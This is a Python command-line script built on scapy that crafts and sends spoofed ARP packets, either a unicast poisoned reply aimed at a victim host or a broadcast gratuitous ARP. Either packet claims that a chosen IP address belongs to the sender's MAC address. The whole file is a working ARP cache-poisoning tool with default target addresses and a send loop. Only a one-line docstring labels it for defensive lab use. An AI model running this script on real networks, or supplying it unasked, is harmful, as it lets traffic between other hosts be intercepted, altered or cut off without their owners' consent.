#!/usr/bin/env python3
"""Craft and send a spoofed ARP (cache-poisoning) packet. Defensive lab use only.
  reply : unicast poisoned ARP reply to the victim (claims spoof_ip is-at our MAC)
  garp  : broadcast gratuitous ARP (claims spoof_ip is-at our MAC)
"""
import argparse
from scapy.all import Ether, ARP, sendp, get_if_hwaddr, conf
conf.verb = 0

def build(iface, variant, spoof_ip, victim_ip, victim_mac):
    ll = get_if_hwaddr(iface)
    if variant == "reply":
        return Ether(src=ll, dst=victim_mac) / ARP(op=2, psrc=spoof_ip, hwsrc=ll,
                                                   pdst=victim_ip, hwdst=victim_mac)
    if variant == "garp":
        return Ether(src=ll, dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=spoof_ip, hwsrc=ll,
                                                            pdst=spoof_ip, hwdst="ff:ff:ff:ff:ff:ff")
    raise SystemExit(f"unknown variant: {variant}")

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--variant", default="reply")
    ap.add_argument("--spoof-ip", default="10.0.0.1")
    ap.add_argument("--victim-ip", default="10.0.0.2")
    ap.add_argument("--victim-mac", default="ff:ff:ff:ff:ff:ff")
    ap.add_argument("--count", type=int, default=5)
    a = ap.parse_args()
    pkt = build(a.iface, a.variant, a.spoof_ip, a.victim_ip, a.victim_mac)
    sendp(pkt, iface=a.iface, count=a.count, inter=0.1, verbose=0)
    print(f"sent arp {a.variant} spoof {a.spoof_ip} is-at {get_if_hwaddr(a.iface)}")
